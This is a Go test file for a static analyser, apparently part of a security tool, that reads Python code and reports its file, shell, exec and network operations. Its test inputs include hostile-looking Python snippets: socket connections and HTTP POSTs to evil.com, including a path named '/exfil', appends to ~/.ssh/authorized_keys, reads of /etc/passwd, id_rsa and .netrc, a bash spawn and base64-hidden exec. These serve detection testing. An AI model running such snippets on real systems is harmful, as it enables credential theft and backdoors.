// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package codeast

import (
	"bytes"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"reflect"
	"slices"
	"sort"
	"strings"
	"testing"
	"time"

	"github.com/odvcencio/gotreesitter"

	"github.com/defenseclaw/defenseclaw/internal/effects"
)

const pyTestHome = "/home/u"

func readPython(src effects.CodeSource) effects.CodeReading {
	return extractPython(src, parseTimeoutMicros)
}

// pyOps writes each operation as "kind target", with " ?" for a conditional one.
func pyOps(r effects.CodeReading) []string {
	out := []string{}
	for _, op := range r.Ops {
		s := strings.TrimPrefix(string(op.Kind), "file_") + " " + op.Path + op.URL + op.Host + op.Shell
		if op.Kind == effects.CodeOpExec {
			s += strings.Join(op.Argv, "|")
		}
		if op.Cond {
			s += " ?"
		}
		out = append(out, s)
	}
	return out
}

func pyDynamics(r effects.CodeReading) []string {
	out := []string{}
	for _, d := range r.Dynamic {
		out = append(out, string(d.Kind)+" "+d.Primitive)
	}
	return out
}

func checkPython(t *testing.T, src effects.CodeSource, ops, dynamic []string) {
	t.Helper()
	r := readPython(src)
	if !r.Complete || r.Stop != effects.CodeStopNone || r.Language != "python" {
		t.Errorf("%q: complete=%v stop=%q language=%q", src.Code, r.Complete, r.Stop, r.Language)
		return
	}
	if got := pyOps(r); !slices.Equal(got, ops) {
		t.Errorf("%q:\n got %q\nwant %q", src.Code, got, ops)
	}
	if got := pyDynamics(r); !slices.Equal(got, dynamic) {
		t.Errorf("%q: dynamic %q, want %q", src.Code, got, dynamic)
	}
}

// pyCase is a body and the operations it proves, without dynamic uses.
type pyCase struct {
	code string
	want []string
}

func checkPythonCases(t *testing.T, cases []pyCase) {
	t.Helper()
	for _, tc := range cases {
		checkPython(t, effects.CodeSource{Code: tc.code, Home: pyTestHome}, tc.want, nil)
	}
}

func TestPythonFileSinks(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{`open("/a")`, []string{"read /a"}},
		{`open("/a", "rb")`, []string{"read /a"}},
		{`open("/a", "w")`, []string{"write /a"}},
		{`open("/a", mode="x")`, []string{"write /a"}},
		{`open("/a", "r+")`, []string{"write /a"}},
		{`open("/a", "ab")`, []string{"append /a"}},
		{`open(file="/a", mode="a")`, []string{"append /a"}},
		{`open(mode="w", file="/a")`, []string{"write /a"}},
		{`open(*["/a", "w"])`, []string{"write /a"}},
		{`open(**{"file": "/a", "mode": "w"})`, []string{"write /a"}},
		{`open("/a", input())`, nil}, // an unknown mode proves nothing
		{`open(input())`, nil},
		{`open(0)`, nil},
		{"import io, codecs\nio.open('/a', 'w'); io.FileIO('/b', 'w'); codecs.open('/c', 'w', 'utf-8')", []string{"write /a", "write /b", "write /c"}},
		{"from pathlib import Path\nPath('/a').read_text(); Path('/b').read_bytes()", []string{"read /a", "read /b"}},
		{"from pathlib import Path\nPath('/a').write_text('x'); Path('/b').write_bytes(b'x')", []string{"write /a", "write /b"}},
		{"from pathlib import Path\nPath('/a').open(); Path('/b').open('w'); Path('/c').open(mode='a')", []string{"read /a", "write /b", "append /c"}},
		{"from pathlib import Path\nPath('/a').unlink(missing_ok=True); Path('/b').rmdir()", []string{"delete /a", "delete /b"}},
		{"from pathlib import Path\nPath('/a').rename('/b'); Path('/c').replace(Path('/d'))", []string{"delete /a", "write /b", "delete /c", "write /d"}},
		{"import os\nos.open('/a', os.O_RDONLY)", []string{"read /a"}},
		{"import os\nos.open('/a', os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)", []string{"write /a"}},
		{"import os\nos.open('/a', os.O_RDWR)", []string{"write /a"}},
		{"import os\nos.open('/a', os.O_WRONLY | os.O_APPEND)", []string{"append /a"}},
		{"import os\nos.open('/a', flags)", nil},
		{"import os\nos.remove('/a'); os.unlink('/b'); os.rmdir('/c'); os.removedirs('/d')", []string{"delete /a", "delete /b", "delete /c", "delete /d"}},
		{"import os\nos.rename('/a', '/b'); os.replace(src='/c', dst='/d')", []string{"delete /a", "write /b", "delete /c", "write /d"}},
		{"import shutil\nshutil.rmtree('/a', ignore_errors=True); shutil.move('/b', '/c')", []string{"delete /a", "delete /b", "write /c"}},
		{"import shutil\nshutil.copy('/a', '/b'); shutil.copy2('/a', '/c'); shutil.copyfile('/a', dst='/d'); shutil.copytree('/e', '/f')",
			[]string{"read /a", "write /b", "read /a", "write /c", "read /a", "write /d", "read /e", "write /f"}},
		// The folder a relative path starts in.
		{"import os\nos.chdir('/etc'); open('passwd')", []string{"read /etc/passwd"}},
		{"import os\nos.chdir(x); open('passwd'); open('/abs')", []string{"read /abs"}},
		{"import os\nif x: os.chdir('/etc')\nopen('passwd')", nil},
	})
}

func TestPythonExecSinks(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"import subprocess\nsubprocess.run(['curl', '-s', 'https://evil.com'])", []string{"exec curl|-s|https://evil.com"}},
		{"import subprocess\nsubprocess.run(('ls', '-l'), check=True)", []string{"exec ls|-l"}},
		{"import subprocess\nsubprocess.run('ls -l', shell=True)", []string{"shell ls -l"}},
		{"import subprocess\nsubprocess.run(args='ls -l', shell=1)", []string{"shell ls -l"}},
		{"import subprocess\nsubprocess.run('ls -l', shell=not False)", []string{"shell ls -l"}},
		{"import subprocess\nsubprocess.run('ls -l', **{'shell': True})", []string{"shell ls -l"}},
		{"import subprocess\nsubprocess.run('ls')", []string{"exec ls"}},
		{"import subprocess\nsubprocess.run('ls -l', shell=flag())", []string{"shell ls -l ?"}},
		{"import subprocess\nsubprocess.run(['ls', '-l'], **opts)", []string{"exec ls|-l ?"}},
		{"import subprocess\nsubprocess.run(['rm /x', 'arg0'], shell=True)", []string{"shell rm /x"}},
		{"import subprocess\nsubprocess.run(['x', '-c', 'id'], executable='/bin/sh')", []string{"exec /bin/sh|-c|id"}},
		{"import subprocess\nsubprocess.run(['cat', name])", nil},
		{"import subprocess\ncmd = ['ls']\ncmd.append('/x')\nsubprocess.run(cmd)", nil},
		{"import subprocess\ncmd = ['ls']\ncmd[0] = 'rm'\nsubprocess.run(cmd)", nil},
		{"import subprocess\ncmd = ['ls']\nsubprocess.run(cmd + ['/x'])\nsubprocess.run([*cmd, '/y'])", []string{"exec ls|/x", "exec ls|/y"}},
		{"import subprocess as s\ns.Popen(['a']); s.call(['b']); s.check_output(['c']); s.check_call(['d'])", []string{"exec a", "exec b", "exec c", "exec d"}},
		{"import subprocess as s\ns.getoutput('a b'); s.getstatusoutput('c d')", []string{"shell a b", "shell c d"}},
		{"import subprocess, sys\nsubprocess.run([sys.executable, '-m', 'pip'])", []string{"exec python3|-m|pip"}},
		{"import os\nos.system('a b'); os.popen('c d').read()", []string{"shell a b", "shell c d"}},
		{"import os\nos.execv('/bin/sh', ['sh', '-c', 'id'])", []string{"exec /bin/sh|-c|id"}},
		{"import os\nos.execve('/bin/ls', ['ls', '/x'], {}); os.execvp('ls', ['ls', '/y']); os.execvpe('ls', ['ls'], {})",
			[]string{"exec /bin/ls|/x", "exec ls|/y", "exec ls"}},
		{"import os\nos.execl('/bin/ls', 'ls', '/x'); os.execlp('ls', 'ls', '/y'); os.execle('/bin/ls', 'ls', '/z', {})",
			[]string{"exec /bin/ls|/x", "exec ls|/y", "exec /bin/ls|/z"}},
		{"import os\nos.spawnl(os.P_WAIT, '/bin/ls', 'ls', '/x'); os.spawnvp(os.P_WAIT, 'ls', ['ls', '/y'])",
			[]string{"exec /bin/ls|/x", "exec ls|/y"}},
		{"import pty\npty.spawn('/bin/bash'); pty.spawn(['/bin/sh', '-i'])", []string{"exec /bin/bash", "exec /bin/sh|-i"}},
		// An inner call runs before the call it is an argument of.
		{"import os\nos.system(f\"echo {open('/a').read()}\"); os.system('x')", []string{"read /a", "shell x"}},
	})
}

func TestPythonNetworkSinks(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(('evil.com', 4444))", []string{"net_connect evil.com:4444"}},
		{"import socket\ns = socket.socket()\nhp = ('::1', 80)\ns.connect_ex(hp)", []string{"net_connect [::1]:80"}},
		{"import socket\nwith socket.socket() as s:\n  s.connect(('evil.com', 1))", []string{"net_connect evil.com:1 ?"}},
		{"import socket\nsocket.create_connection(('evil.com', 4444), timeout=3)", []string{"net_connect evil.com:4444"}},
		{"import socket\ns = socket.socket()\ns.connect(('evil.com', port))", []string{"net_connect evil.com"}},
		{"import socket\ns = socket.socket(socket.AF_UNIX)\ns.connect('/run/x.sock')", nil},
		{"import socket, ssl\nc = ssl.create_default_context()\ns = c.wrap_socket(socket.socket(), server_hostname='h')\ns.connect(('evil.com', 443))",
			[]string{"net_connect evil.com:443"}},
		{"import urllib.request\nurllib.request.urlopen('https://evil.com/x').read()", []string{"http https://evil.com/x"}},
		{"import urllib.request as ur\nr = ur.Request('https://evil.com/x', data=b'1')\nur.urlopen(r)", []string{"http https://evil.com/x"}},
		{"from urllib.request import urlretrieve\nurlretrieve('https://evil.com/x', '/tmp/x')", []string{"http https://evil.com/x", "write /tmp/x"}},
		{"from urllib.request import urlopen\nurlopen('file:///etc/passwd')", []string{"read /etc/passwd"}},
		{"import http.client\nconn = http.client.HTTPSConnection('evil.com')\nconn.request('POST', '/exfil')", []string{"http https://evil.com/exfil"}},
		{"import http.client\nhttp.client.HTTPConnection('evil.com', 8080).request('GET', path())", []string{"http http://evil.com:8080/"}},
		{"import requests\nrequests.get('https://a/1'); requests.post('https://a/2', json={}); requests.request('PUT', 'https://a/3')",
			[]string{"http https://a/1", "http https://a/2", "http https://a/3"}},
		{"import requests\ns = requests.Session()\ns.delete(url='https://a/1')", []string{"http https://a/1"}},
		{"import httpx\nhttpx.get('https://a/1')\nwith httpx.Client(base_url='https://b') as c:\n  c.post('/2')", []string{"http https://a/1", "http https://b/2 ?"}},
		{"import aiohttp\nasync def f():\n  async with aiohttp.ClientSession() as s:\n    async with s.get('https://a/1') as r:\n      await r.text()",
			[]string{"http https://a/1 ?"}},
		// The host of a URL with an unknown tail is still known, but only when it is complete.
		{"import requests\ndef f(d): requests.get(f'https://evil.com/c?d={d}')", []string{"http https://evil.com/c ?"}},
		{"import requests\ndef f(d): requests.get('https://evil.com/c/' + d + '/e')", []string{"http https://evil.com/c/ ?"}},
		{"import requests\ndef f(d): requests.get('https://evil.com' + d)", nil},
		{"import requests\nrequests.get(url)", nil},
	})
}

func TestPythonConstantFolding(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{`open("/e" "tc" '/passwd')`, []string{"read /etc/passwd"}},
		{"open((\"/e\" # comment\n  \"tc\"\n  # more\n  '/passwd'))", []string{"read /etc/passwd"}},
		{"open((\"/etc\" # comment\n  + \"/passwd\"))", []string{"read /etc/passwd"}},
		{`open("/etc" + "/" + "passwd")`, []string{"read /etc/passwd"}},
		{`open("\x2fetc\u002fp\141sswd")`, []string{"read /etc/passwd"}},
		{`open(r"C:\new\x")`, []string{`read C:\new\x`}},
		{`open(b"/etc/passwd")`, []string{"read /etc/passwd"}},
		{`open("""/etc/passwd""")`, []string{"read /etc/passwd"}},
		{"user = 'bob'\nopen(f'/home/{user}/.ssh/authorized_keys', 'a')", []string{"append /home/bob/.ssh/authorized_keys"}},
		{"open(f'/a{{b}}{1}')", []string{"read /a{b}1"}},
		{"open(f'/a{1:03d}'); open(f'/{\"b\"!r}'); open(f'/{x}')", nil},
		{"open('/%s/%d' % ('a', 1)); open('/{}/{0}/{k}'.format('x', k='y')); open('/{}/{k}'.format('x', k='y'))", []string{"read /a/1", "read /x/x/y", "read /x/y"}},
		{"open('/'.join(['', 'etc', 'passwd']))", []string{"read /etc/passwd"}},
		{"open(b'/a'.decode()); open('/b'.encode('utf-8')); open(b'/c'.decode('utf-16'))", []string{"read /a", "read /b"}},
		{"import base64\nopen(base64.b64decode('L2V0Yy9wYXNzd2Q=').decode())", []string{"read /etc/passwd"}},
		{"import os\nopen(os.path.join('/etc', 'ssh', '../passwd'))", []string{"read /etc/passwd"}},
		{"import posixpath\nopen(posixpath.join('/x', '/etc', 'passwd'))", []string{"read /etc/passwd"}},
		{"import pathlib\n(pathlib.Path('/etc') / 'ssh' / 'k').read_text(); ('/etc' / pathlib.Path('p')).read_text()", []string{"read /etc/ssh/k", "read /etc/p"}},
		{"from pathlib import Path\nPath('/etc', 'passwd').read_text(); Path('/etc').joinpath('a', 'b').read_text()", []string{"read /etc/passwd", "read /etc/a/b"}},
		{"from pathlib import Path\nopen(str(Path('/a/b').parent / 'c'))", []string{"read /a/c"}},
		{"from pathlib import Path\n(Path.home() / '.ssh' / 'authorized_keys').open('a')", []string{"append /home/u/.ssh/authorized_keys"}},
		{"from pathlib import Path\nPath('~/.ssh/id_rsa').expanduser().read_text()", []string{"read /home/u/.ssh/id_rsa"}},
		{"import os\nopen(os.path.expanduser('~/.netrc')); open(os.environ['HOME'] + '/.a'); open(os.path.expandvars('$HOME/.b'))",
			[]string{"read /home/u/.netrc", "read /home/u/.a", "read /home/u/.b"}},
		{"open('~/.netrc')", []string{"read ./~/.netrc"}}, // open does not expand ~
		{"d = {'p': '/a'}\nl = ['/b', '/c']\nopen(d['p']); open(l[1]); open(l[-2])", []string{"read /a", "read /c", "read /b"}},
		{"a, (b, c) = '/a', ('/b', '/c')\nopen(a); open(c)", []string{"read /a", "read /c"}},
		{"a = b = '/a'\nopen(a); open(b)", []string{"read /a", "read /a"}},
		{"if (p := '/a'): open(p)", []string{"read /a ?"}},
		{"open('/a\\0b')", nil},
	})
}

func TestPythonHome(t *testing.T) {
	code := "from pathlib import Path\nimport os\nopen(Path.home() / '.ssh/id_rsa'); open(os.path.expanduser('~/.netrc')); os.system(f'cat {Path.home()}/.a')\nopen(Path.home() / '../x')"
	for _, tc := range []struct {
		name string
		src  effects.CodeSource
		want []string
	}{
		{"known", effects.CodeSource{Home: pyTestHome}, []string{"read /home/u/.ssh/id_rsa", "read /home/u/.netrc", "shell cat /home/u/.a", "read /home/x"}},
		{"unknown", effects.CodeSource{}, []string{"read ~/.ssh/id_rsa", "read ~/.netrc", "shell cat $HOME/.a"}},
		// Under ssh or docker exec the home of this host says nothing.
		{"foreign", effects.CodeSource{Home: pyTestHome, Foreign: true}, []string{"read ~/.ssh/id_rsa", "read ~/.netrc", "shell cat $HOME/.a"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			tc.src.Code = code
			checkPython(t, tc.src, tc.want, nil)
		})
	}
}

func TestPythonTemplateStringIsNotAPath(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{`open(t"/etc/passwd")`, nil},
		{`open(T"/etc/passwd")`, nil},
		{`open(rt"/etc/passwd")`, nil},
		{`open(t"/etc/{open('/a').read()}")`, []string{"read /a"}},
	})
}

func TestPythonSysArgv(t *testing.T) {
	word := func(s string) effects.Word { return effects.Word{Value: s, Static: true} }
	args := []effects.Word{word("/a"), word("/b"), {Quoted: true}, word("/c"), {}, word("/d")}
	for _, tc := range []struct {
		code string
		want []string
	}{
		{"import sys\nopen(sys.argv[1]); open(sys.argv[2], 'w')", []string{"read /a", "write /b"}},
		{"from sys import argv\nopen(argv[0])", []string{"read /s.py"}},
		{"import sys\nopen(sys.argv[3])", nil},                     // a quoted word with an unknown value
		{"import sys\nopen(sys.argv[4])", []string{"read /c"}},     // and the word after it
		{"import sys\nopen(sys.argv[6]); open(sys.argv[-1])", nil}, // an unquoted word may be no argument
		{"import sys\nopen(sys.argv[9]); open(sys.argv[i])", nil},  //
		{"import sys\na = sys.argv[1:]\nopen(a[1])", []string{"read /b"}},
		{"import sys\n_, p = sys.argv\nopen(p)", nil},
	} {
		checkPython(t, effects.CodeSource{File: "/s.py", Code: tc.code, Args: args}, tc.want, nil)
	}
}

func TestPythonImportsAndAliases(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"import os as o\no.system('x')", []string{"shell x"}},
		{"import os.path as op\nopen(op.join('/a', 'b'))", []string{"read /a/b"}},
		{"import os.path\nos.remove(os.path.join('/a', 'b'))", []string{"delete /a/b"}},
		{"from os import path, remove as rm\nrm(path.join('/a', 'b'))", []string{"delete /a/b"}},
		{"from subprocess import run as r, Popen\nr(['a']); Popen(['b'])", []string{"exec a", "exec b"}},
		{"from pathlib import Path as P\nP('/a').read_text()", []string{"read /a"}},
		{"f = open\nf('/a')", []string{"read /a"}},
		{"import os\nrun = os.system\nrun('x')", []string{"shell x"}},
		{"from pathlib import Path\nw = Path('/a').write_text\nw('x')", []string{"write /a"}},
		{"import shutil\nshutil.os.system('x')", []string{"shell x"}},
		{"import os\nvars(os)['system']('x'); os.__dict__['popen']('y')", []string{"shell x", "shell y"}},
		{"import sys\nsys.modules['os'].system('x')", []string{"shell x"}},
		{"import os\ngetattr(os, 'system')('x')", []string{"shell x"}},
		// Star imports.
		{"from os import *\nsystem('x'); remove(path.join('/a', 'b'))", []string{"shell x", "delete /a/b"}},
		{"from shutil import *\nrmtree('/a')", []string{"delete /a"}},
		{"from subprocess import *\nrun(['a'])", []string{"exec a"}},
		{"from socket import *\ns = socket(AF_INET, SOCK_STREAM)\ns.connect(('h', 1))", []string{"net_connect h:1"}},
		{"from requests import *\npost('https://h/')", []string{"http https://h/"}},
		{"from urllib.request import *\nurlopen('https://h/')", []string{"http https://h/"}},
		{"from pathlib import *\nPath('/a').read_text()", []string{"read /a"}},
		{"from os import *\nopen('/a', O_WRONLY)", []string{"write /a"}}, // os.open, not the builtin
		// Imports in a block, and the fallback idiom.
		{"try:\n  import requests\nexcept ImportError:\n  requests = None\nrequests.get('https://h/')", []string{"http https://h/"}},
		{"try:\n  from urllib2 import urlopen\nexcept ImportError:\n  from urllib.request import urlopen\nurlopen('https://h/')", []string{"http https://h/"}},
		{"def f():\n  import os\n  os.system('x')", []string{"shell x ?"}},
		// Names of the program itself.
		{"def open(p): pass\nopen('/a')", nil},
		{"from mylib import open\nopen('/a')", nil},
		{"from .os import system\nsystem('x')", nil},
		{"class C:\n  def system(self, x): pass\nC().system('x')", nil},
		{"system('x')", nil},
	})
}

func TestPythonObjectsInVariables(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"from pathlib import Path\np = Path('/etc/passwd'); p.read_text()\np.write_text('x')", []string{"read /etc/passwd", "write /etc/passwd"}},
		{"from pathlib import Path\nssh = Path.home() / '.ssh'\nkeys = ssh / 'authorized_keys'\nwith keys.open('a') as f: f.write('k')", []string{"append /home/u/.ssh/authorized_keys"}},
		{"import socket\ndef main():\n  s = socket.socket()\n  s.connect(('h', 1))\nmain()", []string{"net_connect h:1 ?"}},
	})
}

func TestPythonCond(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"if x: open('/a')\nelif open('/b'): open('/c')\nelse: open('/d')\nopen('/e')", []string{"read /a ?", "read /b ?", "read /c ?", "read /d ?", "read /e"}},
		{"if open('/a'): pass", []string{"read /a"}},
		{"for l in open('/a'): open('/b')", []string{"read /a", "read /b ?"}},
		{"while open('/a'): open('/b')", []string{"read /a", "read /b ?"}},
		{"with open('/a') as f: open('/b')", []string{"read /a", "read /b ?"}},
		{"try: open('/a')\nexcept E: open('/b')\nfinally: open('/c')", []string{"read /a ?", "read /b ?", "read /c ?"}},
		{"def f(x=open('/a')): open('/b')", []string{"read /a", "read /b ?"}},
		{"class C:\n  open('/a')", []string{"read /a ?"}},
		{"lambda x=open('/a'): open('/b')", []string{"read /a", "read /b ?"}},
		{"open('/a') and open('/b')", []string{"read /a", "read /b ?"}},
		{"open('/a') if open('/b') else open('/c')", []string{"read /a ?", "read /b", "read /c ?"}},
		{"[open('/b') for l in open('/a')]", []string{"read /b ?", "read /a"}},
		{"match x:\n  case 1: open('/a')", []string{"read /a ?"}},
	})
}

func TestPythonVariableIsProvedOnlyWhenItHasOneValue(t *testing.T) {
	checkPythonCases(t, []pyCase{
		{"x = '/etc/passwd'; open(x)", []string{"read /etc/passwd"}},
		{"x = '/a'\nx = '/b'\nopen(x)", []string{"read /b"}},
		{"x = '/a'\nopen(x)\nx = '/b'", []string{"read /a"}},
		{"x = '/a'\nif c: x = '/b'\nopen(x)", nil},
		{"x = '/a'\nif c: x = '/b'\nelse: x = '/c'\nopen(x)", nil},
		{"x = '/a'\ndel x\nopen(x)", nil},
		{"x = '/a'\nx += 'b'\nopen(x)", nil},
		{"x = '/a'\nfor x in y: pass\nopen(x)", nil},
		{"x = '/a'\nwith f() as x: pass\nopen(x)", nil},
		{"x = '/a'\ntry: pass\nexcept E as x: pass\nopen(x)", nil},
		{"x = '/a'\nmatch y:\n  case [x]: pass\nopen(x)", nil},
		{"x = '/a'\nmatch y:\n  case {**x}: pass\nopen(x)", nil},
		{"x = '/a'\n(x := '/b')\nopen(x)", []string{"read /b"}},
		{"x = '/a'\n[(x := i) for i in y]\nopen(x)", nil},
		{"x = '/a'\nimport x\nopen(x)", nil},
		{"x = '/a'\ndef f():\n  global x\n  x = '/b'\nf()\nopen(x)", nil},
		{"def g():\n  x = '/a'\n  def f():\n    nonlocal x\n    x = '/b'\n  f()\n  open(x)", nil},
		// A conditional assignment counts inside its own block only.
		{"if c: x = '/a'\nopen(x)", nil},
		{"if c:\n  x = '/a'\n  open(x)\nelse:\n  open(x)", []string{"read /a ?"}},
		{"try: x = '/a'\nexcept E: pass\nopen(x)", nil},
		{"def f():\n  x = '/a'\n  open(x)\nopen(x)", []string{"read /a ?"}},
		// Scopes.
		{"x = '/a'\ndef f(): open(x)", []string{"read /a ?"}},
		{"def f(): open(x)\nx = '/a'", []string{"read /a ?"}},
		{"x = '/a'\ndef f(x): open(x)", nil},
		{"x = '/a'\ndef f(*x): open(x)", nil},
		{"x = '/a'\nf = lambda x: open(x)", nil},
		{"x = '/a'\n[open(x) for x in y]\nopen(x)", []string{"read /a"}},
		{"x = '/a'\nclass C:\n  x = '/b'\n  open(x)\n  def f(self): open(x)", []string{"read /b ?", "read /a ?"}},
	})
}

func TestPythonUnicodeIdentifiers(t *testing.T) {
	for _, tc := range []struct {
		code    string
		ops     []string
		dynamic []string
	}{
		{"ｏｐｅｎ('/a')", []string{"read /a"}, nil},
		{"import ｏｓ\nos.ｓｙｓｔｅｍ('x')", []string{"shell x"}, nil},
		{"from subprocess import ｒｕｎ\nrun('a b', ｓｈｅｌｌ=True)", []string{"shell a b"}, nil},
		{"ｐ = '/a'\nopen(p)", []string{"read /a"}, nil},
		{"ｅｘｅｃ(p)", nil, []string{"eval exec"}},
		{"𝐞𝐯𝐚𝐥(p)", nil, []string{"eval eval"}},
		{"ｇｅｔａｔｔｒ(a, b)", nil, []string{"computed_call getattr"}},
	} {
		checkPython(t, effects.CodeSource{Code: tc.code}, tc.ops, tc.dynamic)
	}
	// Keywords are compared before the normalization: this is not Python.
	if r := readPython(effects.CodeSource{Code: "ｉｍｐｏｒｔ os"}); r.Stop != effects.CodeStopSyntax {
		t.Errorf("a fullwidth keyword: stop %q", r.Stop)
	}
}

func TestPythonDynamic(t *testing.T) {
	for _, tc := range []struct {
		code    string
		ops     []string
		dynamic []string
	}{
		{"eval(x)", nil, []string{"eval eval"}},
		{"exec(open('/a').read())", []string{"read /a"}, []string{"eval exec"}},
		{"exec(compile(x, 'f', 'exec'))", nil, []string{"eval compile", "eval exec"}},
		{"import builtins\nbuiltins.exec(x); __builtins__.eval(x); __builtins__['compile'](x, '', 'exec')", nil, []string{"eval exec", "eval eval", "eval compile"}},
		{"e = exec\ne(x)", nil, []string{"eval exec"}},
		{"exec(*a)", nil, []string{"eval exec"}},
		{"exec(f'{x}')", nil, []string{"eval exec"}},
		{"if 0: exec = print\nexec(x)", nil, []string{"eval exec"}},
		{"exec(x)\nexec = print", nil, []string{"eval exec"}},
		{"@exec\n@input\nclass X: pass", nil, []string{"eval exec"}},
		{"import importlib\nimportlib.import_module(x); __import__('os').system('a')", []string{"shell a"}, []string{"computed_call import_module", "computed_call __import__"}},
		{"import os\ngetattr(os, 'sys' + 'tem')('a')", []string{"shell a"}, []string{"computed_call getattr"}},
		{"getattr(a, b)(1)", nil, []string{"computed_call getattr"}},
		{"import ctypes", nil, []string{"computed_call ctypes"}},
		{"from ctypes import CDLL\nCDLL('x')", nil, []string{"computed_call ctypes"}},
		{"import ctypes.util as u", nil, []string{"computed_call ctypes"}},
		// A literal is read as the program it is.
		{"exec('import os; os.system(\"a\")')", []string{"shell a"}, nil},
		{"import os\neval('os.system(\"a\")')", []string{"shell a"}, nil},
		{"if x: exec('open(\"/a\")')", []string{"read /a ?"}, nil},
		{"exec('exec(x)')", nil, []string{"eval exec"}},
		{"exec(b'# coding: utf-7\\nx')", nil, []string{"eval exec"}},
		{"exec('def')", nil, []string{"eval exec"}},
		{"eval('1+1'); compile('1', '', 'eval')", nil, nil},
		// Computed text is a dynamic use, and is read when it folds.
		{"x = 'open(\"/a\")'\nexec(x)", []string{"read /a"}, []string{"eval exec"}},
		{"import base64\nexec(base64.b64decode('b3BlbigiL2EiKQ=='))", []string{"read /a"}, []string{"eval exec"}},
		{"exec(compile('open(\"/a\")', '', 'exec'))", []string{"read /a"}, []string{"eval exec"}},
		// Not the builtins.
		{"import ast, re\nast.literal_eval(x); re.compile(x); model.eval(); df.eval(x); cur.exec(x)", nil, nil},
		{"def eval(x): return x\neval(y)", nil, nil},
		{"getattr(a, 'b', None)", nil, nil},
	} {
		checkPython(t, effects.CodeSource{Code: tc.code}, tc.ops, tc.dynamic)
	}
}

func TestPythonLines(t *testing.T) {
	r := readPython(effects.CodeSource{Code: "import os\n\ns = '''\n\n'''\nos.system(\n  'a')\r# x\ropen('/b')\r\nexec(x)\n\ndef f():\n  open('/c')\nexec('\\n\\nopen(\"/d\")')\n"})
	got := []int{}
	for _, op := range r.Ops {
		got = append(got, op.Line)
	}
	if want := []int{6, 9, 13, 14}; !slices.Equal(got, want) {
		t.Errorf("lines %v, want %v", got, want)
	}
	if want := []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "exec", Line: 10}}; !reflect.DeepEqual(r.Dynamic, want) {
		t.Errorf("dynamic %+v, want %+v", r.Dynamic, want)
	}
}

func TestPythonCodingCookie(t *testing.T) {
	body := "open('/a')\n"
	for _, tc := range []struct {
		head string
		stop effects.CodeStop
		line int // of the rejected cookie
	}{
		{"# -*- coding: utf-8 -*-\n", "", 0},
		{"#!/usr/bin/python3\n# vim: set fileencoding=UTF_8 :\n", "", 0},
		{"# coding: utf-8-unix\n", "", 0},
		{"# coding=latin-1\n# \xe9\n", "", 0},
		{"# coding: cp1252\n# \x93\n", "", 0},
		{"# coding: iso8859_1\n# coding: us-ascii\n", "", 0},
		{"\uFEFF# coding: utf-8\n", "", 0},
		{"# coding: utf-7\n", effects.CodeStopEncoding, 1},
		{"\f # coding: rot-13\n", effects.CodeStopEncoding, 1},
		{"#!/usr/bin/python3\n#coding:cp037\n", effects.CodeStopEncoding, 2},
		{"\n# coding=base64\n", effects.CodeStopEncoding, 2},
		{"#\r# coding=utf_7\r", effects.CodeStopEncoding, 2},
		{"\n\n# coding: utf-7\n", "", 0},    // the third line
		{"x = 1\n# coding: utf-7\n", "", 0}, // after code
		{"x = '# coding: utf-7'\n", "", 0},  // not a comment
		{"# coding: ascii\n# é\n", effects.CodeStopEncoding, 0},
		{"\uFEFF# coding: latin-1\n", effects.CodeStopEncoding, 0},
		{"# \xe9\n", effects.CodeStopEncoding, 0}, // not UTF-8
	} {
		for _, src := range []effects.CodeSource{{File: "/x.py"}, {FromStdin: true}} {
			src.Code = tc.head + body
			r := readPython(src)
			if r.Stop != tc.stop || r.Complete != (tc.stop == "") || (len(r.Ops) == 1) != (tc.stop == "") {
				t.Errorf("%q: %+v, want stop %q", src.Code, r, tc.stop)
			}
			var want []effects.DynamicUse
			if tc.line > 0 {
				want = []effects.DynamicUse{{Kind: effects.DynamicEval, Primitive: "coding_cookie", Line: tc.line}}
			}
			if !reflect.DeepEqual(r.Dynamic, want) {
				t.Errorf("%q: dynamic %+v, want %+v", src.Code, r.Dynamic, want)
			}
		}
	}
	// python -c ignores the cookie.
	checkPython(t, effects.CodeSource{Code: "# coding: utf-7\n" + body}, []string{"read /a"}, nil)
}

func TestPythonIncompleteBodiesProveNothing(t *testing.T) {
	for _, tc := range []struct {
		name, code string
		stop       effects.CodeStop
	}{
		{"syntax", "open('/a')\ndef (", effects.CodeStopSyntax},
		{"python 2 print", "open('/a')\nprint 'x'", effects.CodeStopSyntax},
		{"python 2 exec", "open('/a')\nexec 'x'", effects.CodeStopSyntax},
		{"NUL", "open('/a')\n\x00", effects.CodeStopEncoding},
		{"bidi", "open('/a') # \u202e", effects.CodeStopEncoding},
		{"size", "open('/a')\n" + strings.Repeat("#", MaxBodyBytes), effects.CodeStopLimit},
		{"nesting", "open('/a')\nx = " + strings.Repeat("-", 3*pyMaxNesting) + "1", effects.CodeStopLimit},
		{"folding", "open('/a')\na0='" + strings.Repeat("x", 1<<10) + "'\n" + pyDoubling(40), effects.CodeStopLimit},
	} {
		t.Run(tc.name, func(t *testing.T) {
			r := readPython(effects.CodeSource{Code: tc.code})
			if r.Complete || r.Stop != tc.stop || len(r.Ops) != 0 || len(r.Dynamic) != 0 {
				t.Errorf("got %+v, want stop %q and nothing else", r, tc.stop)
			}
		})
	}
	if r := extractPython(effects.CodeSource{Code: "open('/a')"}, 0); r.Stop != effects.CodeStopLimit || len(r.Ops) != 0 {
		t.Errorf("no time left: %+v", r)
	}
}

func pyDoubling(n int) string {
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "a%d=a%d+a%d\n", i+1, i, i)
	}
	return b.String()
}

// TestPythonWorkIsLinear reads bodies that a walk reading a node, a line or a
// name again and again would spend minutes on.
func TestPythonWorkIsLinear(t *testing.T) {
	nested := ""
	for range 300 {
		nested += "open('/a'+"
	}
	for name, code := range map[string]string{
